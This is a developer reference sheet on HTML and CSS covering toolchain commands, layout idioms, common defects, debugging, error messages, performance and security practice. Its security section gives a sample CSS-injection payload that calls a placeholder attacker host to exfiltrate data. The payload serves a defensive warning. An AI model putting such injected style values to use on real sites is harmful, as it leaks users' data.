# HTML / CSS

## Poster

| Fact | Value |
|---|---|
| Paradigm / type system | Declarative markup + cascade. No type system: values are validated per-property at parse time, structure only by the validator |
| Runtime or VM | The browser engine (Blink, Gecko, WebKit). No VM, no compile step — text is parsed and rendered |
| Package and build tool | npm + Vite; PostCSS or Lightning CSS for transforms |
| Test runner | Playwright (real browser); Vitest + Testing Library for DOM units |
| Linter | stylelint (CSS), html-validate (HTML), eslint-plugin-jsx-a11y (a11y) |
| Formatter | Prettier |
| Debugger | Browser DevTools — Elements, Computed, Layout, Network |
| Profiler | DevTools Performance panel; Lighthouse for lab metrics, CrUX for field data |

## Snapshot

CSS has no type system and no error channel: an unknown property or an invalid value is dropped at parse time, so a typo makes a whole declaration vanish while the page keeps rendering. The cascade is the closest thing to semantics — specificity, source order, layer order and importance decide a winner for every property, and the engine will never report that two rules disagreed. HTML is parsed by an error-tolerant algorithm defined in the spec — bad nesting is silently restructured rather than rejected, which is why "it validates" and "it works" are different questions. Memory is the GC'd DOM plus a style engine that recomputes, lays out and paints; the main thread is single-threaded with an event loop, while CSS transitions, `transform`/`opacity` animations and scrolling can run on the compositor off the main thread. Nothing is built: files are served as text, and a bundler only concatenates and minifies. Today it is every web UI, most desktop app shells (Electron, Tauri) and email — where the target is not a modern engine but a decade-old, table-based subset.

## Project structure

```
my-site/
├── index.html            # one <h1>, one <main>, landmarks in document order
├── about.html
├── assets/
│   ├── fonts/            # woff2 only, subset to the glyphs used
│   └── img/              # avif/webp + 2x; dimensions set in the markup
├── css/
│   ├── tokens.css        # custom properties: colour, space, type scale
│   ├── base.css          # reset, box-sizing, default typography
│   ├── layout.css        # page shell: grid areas, container widths
│   ├── components/
│   │   └── card.css      # one file per component, no page knowledge
│   └── print.css         # @media print only; print rules never live inline
├── js/
│   └── main.js           # module entry, loaded with type="module"
├── tests/
│   └── smoke.spec.js     # Playwright: each page at 360 px, asserts no overflow
├── public/               # copied verbatim: favicon, robots.txt
└── package.json
```

Beginners most often put styles in `<style>` blocks and `style="..."` attributes, where nothing can find or override them, and page-specific rules inside a shared component file, which is how a stylesheet acquires knowledge of one page. Assets get committed next to the code that references them (`css/hero.jpg`) instead of under `assets/`, so the build cannot rewrite or hash them. Print and email styles get mixed into the screen stylesheet, where every later rule has to fight them, instead of living in their own media block or file.

## Toolchain

```bash
# create
npm create vite@latest my-site -- --template vanilla
cd my-site && npm install

# run / build / preview
npm run dev                      # http://localhost:5173 with HMR
npm run build                    # -> dist/
npx vite preview                 # serve dist/ as built
npx serve dist                   # plain static server, no transforms

# lint and format (stylelint needs .stylelintrc.json with
# {"extends": "stylelint-config-standard"} or it exits with a config error)
npm i -D stylelint stylelint-config-standard html-validate prettier
npx stylelint "**/*.css" --fix
npx html-validate "**/*.html"
npx prettier --check .
npx prettier --write .

# "type check": there is no type checker; validate values against the
# property grammar instead
npx csstree-validator css/            # one file or one directory

# test
npm i -D @playwright/test && npx playwright install
npx playwright test
npx playwright test --headed --debug        # step through in a real browser
npx playwright screenshot --viewport-size=360,800 http://localhost:5173 shot.png

# accessibility and performance
npx lighthouse http://localhost:5173 --only-categories=accessibility,performance --view

# package: what actually ships over the wire
npm run build
du -sh dist/assets/*                    # per-file weight on disk
gzip -c dist/assets/*.css | wc -c       # transfer size, which is the number that matters

# verify the delivered artefact, not the dev server
curl -sI http://localhost:4173/ | grep -iE 'content-security-policy|cache-control'
curl -s http://localhost:4173/ | grep -c 'loading="lazy"'   # did the build keep the attribute

# debug against a real browser, with a step-through inspector and a trace
npx playwright open http://localhost:5173
npx playwright test --trace on          # then: npx playwright show-trace trace.zip
```

## Idioms that matter

- Set `box-sizing: border-box` on `*, *::before, *::after` first. With `content-box`, padding and border add to the declared width, so every width you calculate by hand is wrong by the padding.
- Give a flex or grid child `min-width: 0` (or `min-height: 0`) when it must shrink. The default `min-width: auto` refuses to go below the content's intrinsic size, so long text overflows instead of wrapping.
- Grid for two dimensions, flex for one, normal flow for prose. Forcing flex onto paragraphs breaks baseline alignment and hyphenation for no gain.
- Use logical properties — `margin-inline`, `padding-block`, `inset-inline-start`. One stylesheet then works in RTL without a second override file.
- Use `clamp()` for fluid type and spacing instead of a stack of media queries: fewer breakpoints, and no gaps between them.
- Size by content and cap by maximum: `width: 100%; max-width: 60ch` survives every viewport; a fixed pixel width does not.
- Keep specificity flat and single-class, and order concerns with `@layer` (reset < base < layout < components < utilities) instead of escalating selectors.
- `:where()` has zero specificity — use it for resets so anything can override. `:is()` takes the specificity of its most specific argument.
- Custom properties inherit, are not validated at parse time, and cannot be animated until registered with `@property` (which gives them a type and a default).
- `!important` reverses layer order: for important declarations the *earlier* layer wins. That is why one `!important` in a reset beats all your component code.
- Use `aspect-ratio` with `object-fit` instead of the padding-top percentage hack; it reserves space before the image loads, which is what prevents layout shift.
- Prefer semantic elements — `<button>`, `<label for>`, `<dialog>` — because keyboard handling, focus management and the accessibility tree come with them. A `div` with a click handler has none of that.

## Top defects

| Defect | How it shows up | Fix |
|---|---|---|
| No `<meta name="viewport" content="width=device-width, initial-scale=1">` | Page renders zoomed out and tiny on a phone | Add it as the first thing in `<head>` |
| Flex child refuses to shrink | Text overflows the card, horizontal scrollbar appears | `min-width: 0` on the child |
| `box-sizing` not reset | Widths are always padding too wide; nested boxes drift | Global `border-box` rule |
| `height: 100%` with no sized ancestor | Container collapses to zero height | `min-height: 100dvh` on the container |
| Fixed height on a text container | Text clipped, or overflows at other widths | `min-height`, never `height` |
| `<button>` inside a `<form>` with no `type` | Clicking reloads the page and loses state | `type="button"` unless it submits |
| Specificity war | Rules "not applying"; `!important` spreading | Flat single-class selectors, `@layer` |
| `z-index` ignored | Element stays behind despite 9999 | Position the element, or note that an ancestor `transform`/`filter` made a stacking context |
| Margin collapse | Unexplained gaps between blocks | Padding, `display: flow-root`, or flex/grid parent |
| Long unbroken string (URL, token, ID) | Horizontal scroll that no width fixes | `overflow-wrap: anywhere` on the container |
| Images with no `width`/`height` | Content jumps as images load (CLS) | Attributes or `aspect-ratio` |
| Missing `alt`, unlabelled inputs | Screen readers announce nothing; clicking a label misses | `alt` (or `alt=""`), `<label for>` |
| `outline: none` on `:focus` | Keyboard users cannot see where they are | `:focus-visible` with a visible ring |
| Colour as the only signal | Error/success indistinguishable to colour-blind users | Add text or an icon; check 4.5:1 |
| `position: fixed` moves under a `transform` ancestor | Modal drifts, backdrop misaligned | Render it outside the transformed subtree, or use `<dialog>` |
| `100vh` on mobile | Content sits under the browser chrome | `100dvh` |
| Late-loading webfont | Invisible or reflowing text | `font-display: swap`, preload the one face above the fold |
| Absolute positioning used for layout | Overlap appears at a width you never tested | Flex/grid for relationships, `inset` only for overlays |

## Debugging

Attach by opening DevTools (F12 / Cmd-Opt-I) on the live page; for a scripted session, `npx playwright test --debug` opens the inspector and a step-through timeline, and `npx playwright show-trace trace.zip` replays network, DOM snapshots and console. CSS has no stack trace: the substitute is the Styles pane's "Inherited from" chain plus the Computed pane, which shows the winning value and links back to the rule that set it.

- `getComputedStyle($0).getPropertyValue('display')` — the value that actually won for the selected element (`$0` is the Elements selection).
- `$0.matches('.card')` and `$0.closest('section')` — confirm the selector you wrote matches this node.
- In the Styles pane, toggle declarations off one at a time; faster and more certain than reading 400 lines.
- Layout pane → grid/flex overlay: shows tracks, gaps and line names on the page.
- `* { outline: 1px solid red }` pasted in the console stylesheet finds the element causing horizontal scroll in seconds.
- Force states with the `:hov` checkbox to debug `:hover`, `:focus-visible` and `:active` styling without holding a key.
- `document.documentElement.scrollWidth > document.documentElement.clientWidth` confirms real overflow before you hunt for it.
- Check the device toolbar at a narrow width before believing a layout bug is a CSS bug — most "elements overlap" reports come from a viewport the author never opened.

Three tells that identify the usual culprit: the rule is present in Styles but struck through, so a later duplicate or a higher-specificity selector won — the winner is listed above it. The page scrolls sideways but nothing looks wide — an unbroken string, or a flex child with `min-width: auto`. A `z-index` has no effect at all — the element is not positioned and not a flex/grid item, so `z-index` does not apply to it.

## Error decoder

| Message | What it means | What to do |
|---|---|---|
| `Refused to apply style ... MIME type ('text/html')` | The CSS path is wrong and the server returned the 404 page | Fix the path and the case; check the Network tab for a 404 |
| `Uncaught SyntaxError: Unexpected token '<'` | A `<script src>` points at HTML, not JS | Correct the `src`, or the build output path |
| `Mixed Content: requested an insecure resource` | HTTPS page loading `http://` assets | Use `https://` or a protocol-relative path |
| `blocked by CORS policy: No 'Access-Control-Allow-Origin'` | Font/image/module fetched cross-origin without a header | Serve from the same origin, or add the header server-side |
| `Refused to load ... violates the Content Security Policy` | A CSP directive blocks the resource | Add a nonce/hash or widen the directive narrowly |
| `[Violation] 'click' handler took 240ms` | A long task blocking the main thread | Break the work up, or move it to a worker |
| `[DOM] Found 2 elements with non-unique id` | Duplicate `id`, so `label for`, `aria-*` and `getElementById` hit the wrong node | Make ids unique; use classes for styling |
| `An invalid form control with name='x' is not focusable` | A hidden or `display:none` field is `required`, so submit is blocked silently | Drop `required`, or hide with a technique that keeps it focusable |
| `stylelint: Unexpected unknown property "colr"` | Typo the browser silently drops | Fix the property name |
| `html-validate: <div> is not permitted as child of <ul>` | Invalid content model, restructured by the parser | Use `<li>`, or change the parent |
| `html-validate: Attribute "for" refers to a non-existent ID` | Broken label association | Correct the `for` value |
| `The resource ... was preloaded using link preload but not used` | Preload hint for something the page never uses | Remove the preload; it competes for bandwidth |
| `Font from origin ... has been blocked ... CORS` | Webfont fetched cross-origin without CORS headers | Serve fonts from the same origin or add `Access-Control-Allow-Origin` |
| `Failed to execute 'appendChild' on 'Node'` | The parent is `null` — the script ran before the element existed | Move the script to the end, use `defer`, or wait for `DOMContentLoaded` |

## Performance

The cost is network first (bytes, then round trips, then render-blocking requests), then layout and paint, then main-thread JavaScript. Measure with Lighthouse for the lab number and CrUX for what real users get, then reproduce in the Performance panel with CPU throttling at 4x — an unthrottled profile of a fast machine hides almost every real problem. If layout dominates the flame chart, look for forced synchronous layout from interleaved reads and writes before touching a single declaration.

1. Ship less. Unused CSS is routinely more than half the stylesheet; split per page or purge, and check the coverage view in DevTools.
2. Inline critical CSS for the first viewport, defer the rest, and never chain `@import` — each one is a serial round trip.
3. Images: correct intrinsic size via `srcset`/`sizes`, AVIF or WebP, `loading="lazy"` below the fold, and explicit dimensions so nothing shifts.
4. Fonts: subset to the glyphs used, `woff2`, `font-display: swap`, preload only the face above the fold.
5. Stop layout thrash in JS: read all geometry first, then write; interleaved `offsetHeight` reads after style writes force a synchronous layout each time.
6. Animate only `transform` and `opacity` — they are compositor-only. Animating `width`, `top`, `height` or `box-shadow` runs layout or paint on every frame.
7. `content-visibility: auto` with `contain-intrinsic-size` on long lists skips rendering of offscreen sections.
8. Add `contain: layout paint` to self-contained widgets so style and layout work stays inside them.

A common waste of time is optimising selector performance — "deep selectors are slow" — on a modern engine that matches right to left and treats selector cost as noise beside network and layout. Minifying a 12 KB stylesheet or hand-ordering properties for the parser is the same category of work, and so is pre-emptively adding `will-change` everywhere: it promotes layers, which raises memory and paint cost instead of lowering it.

## Security

- **`innerHTML` with untrusted data** is the standard XSS entry point. Use `textContent`, and a maintained sanitizer only when HTML genuinely must be preserved; enable Trusted Types so the assignment cannot happen at all.
- **No Content-Security-Policy** lets any injected string execute. Ship a policy with nonces or hashes and no `unsafe-inline`; a CSP is the difference between a reflected string and a breach.
- **Third-party CSS or JS from a CDN without `integrity`** is a supply-chain hole — whoever controls the CDN controls your origin. Add Subresource Integrity plus `crossorigin`, or self-host.
- **`target="_blank"` without `rel="noopener"`** lets the opened page rewrite yours through `window.opener`. Modern browsers imply it, but state it for older ones and for `noopener`'s siblings `noreferrer`.
- **CSS injection from user-controlled style values** is real exfiltration: a `background: url(https://attacker/?v=…)` or an injected `@import` leaks data and can restyle a login form. Never interpolate user input into a stylesheet; restrict it to a validated allowlist of tokens.
- **No `frame-ancestors` / `X-Frame-Options`** allows clickjacking — your page framed invisibly under a decoy. Send `frame-ancestors 'none'` unless embedding is a feature.
- **`postMessage` without an origin check** accepts commands from any frame. Always compare `event.origin` against an allowlist before acting on `event.data`.
- **Sensitive fields without `autocomplete` hints and a form posting over HTTP** leak credentials to the network and to the password manager. Use `autocomplete="current-password"`, HTTPS only, and never put tokens in URLs.

## Review checklist

1. Viewport meta present, and the layout survives 360 px wide with no horizontal scroll.
2. `box-sizing: border-box` set globally; no fixed `height` on anything containing text.
3. Semantic landmarks and real `<button>`/`<a>` elements instead of clickable `div`s; no interactive element nested inside another.
4. Every image has `alt` and dimensions; every input has a `<label for>` or `aria-label`; ids are unique.
5. Focus is visible and the tab order matches the visual order; `outline` is not suppressed.
6. Contrast checked at 4.5:1 for body text; no meaning carried by colour alone.
7. Specificity is flat and single-class; every `!important` has a comment saying why.
8. `prefers-reduced-motion` respected; animations touch only `transform` and `opacity`.
9. No `innerHTML` with data that came from a user, a URL or an API; CSP present and not `unsafe-inline`.
10. Fonts and images are sized, subset and lazy where appropriate — no layout shift on load.
11. Logical properties used for anything directional, so RTL does not need a second stylesheet.
12. Markup validates, and any validator warning that was deliberately ignored is explained in the diff.

## Primary sources and version checks

These are primary documentation entry points, not a claim that every statement above is current for every release. Before relying on a version-sensitive command, API, compiler flag, runtime guarantee, or security behaviour, check the exact version used by the target project and record the version/date in the review. If an official source moves, locate its current canonical replacement rather than silently substituting a third-party summary.

- [https://developer.mozilla.org/en-US/docs/Web/HTML](https://developer.mozilla.org/en-US/docs/Web/HTML)
- [https://developer.mozilla.org/en-US/docs/Web/CSS](https://developer.mozilla.org/en-US/docs/Web/CSS)
